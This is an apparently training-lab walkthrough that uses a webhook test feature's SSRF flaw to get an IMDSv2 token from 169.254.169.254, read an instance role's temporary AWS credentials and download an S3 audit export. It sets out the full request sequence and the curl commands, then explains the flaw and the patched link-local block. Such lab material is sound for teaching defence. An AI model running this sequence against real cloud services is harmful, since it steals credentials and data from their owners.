# CLD-03 · A token first

## Goal

Read the newest object of the `nexalink-hooks-audit` bucket. The hooks service runs with an instance role, and its
metadata service asks for a session token first (IMDSv2): a plain `GET` of the credentials answers `401`.

## Steps

1. Open http://127.0.0.1:9080 and sign in as `maya.chen` (password `NexaLink!2026`).
2. Go to **Automations** and open **Tell the CRM about new customer links**. The **Custom HTTP action** card has a
   method, a URL, headers (one `Name: value` per line) and a body, and **Run test** sends the action as configured
   and shows the answer. Run it once as saved: the **Test run · POST** panel shows `HTTP 200`.
3. Try the credentials directly. Set the method to `GET`, the URL to
   `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, clear the headers and run the test. The panel
   shows `HTTP 401`: this metadata service wants a token.
4. Ask for a token. Set:

   ```
   Method:  PUT
   URL:     http://169.254.169.254/latest/api/token
   Headers: X-aws-ec2-metadata-token-ttl-seconds: 21600
   ```

   and run the test. The panel shows `HTTP 200` and the token as the body.
5. Use the token. Set the method back to `GET`, the URL to
   `http://169.254.169.254/latest/meta-data/iam/security-credentials/` and the headers to

   ```
   X-aws-ec2-metadata-token: <the token>
   ```

   The answer names the role, `nexalink-hooks-svc`. Add the role to the URL
   (`…/security-credentials/nexalink-hooks-svc`) and run again: the answer is a JSON document with `AccessKeyId`,
   `SecretAccessKey` and `Token`.
6. Use the credentials against NexaLink's object storage (S3-compatible, at `http://127.0.0.1:9080/storage`):

   ```
   export AWS_ACCESS_KEY_ID=… AWS_SECRET_ACCESS_KEY=… AWS_SESSION_TOKEN=…
   curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
     -H "x-amz-security-token: $AWS_SESSION_TOKEN" "http://127.0.0.1:9080/storage/nexalink-hooks-audit?list-type=2"
   curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
     -H "x-amz-security-token: $AWS_SESSION_TOKEN" \
     http://127.0.0.1:9080/storage/nexalink-hooks-audit/exports/2026-12-23/audit-export.jsonl
   ```

   The listing shows `exports/2026-12-23/audit-export.jsonl` as the newest object. Storage serves it to the
   credentials minted for your test run, and the academy marks the lab solved.

## Why it works

IMDSv2 protects against SSRF that can only send a `GET` with fixed headers: the token request needs `PUT` and a
custom header. This feature lets the user choose both, and its only check is that the URL starts with `http://` or
`https://`. A server-side request that controls the method and the headers gets the token like any client on the
instance would.

## In the patched build

The test run goes through `safe_fetch`: `169.254.169.254` is link-local and refused before any connection is made,
whatever the method or headers. The panel shows only "We couldn't fetch that URL.", and the academy records the
attempt as *blocked*.
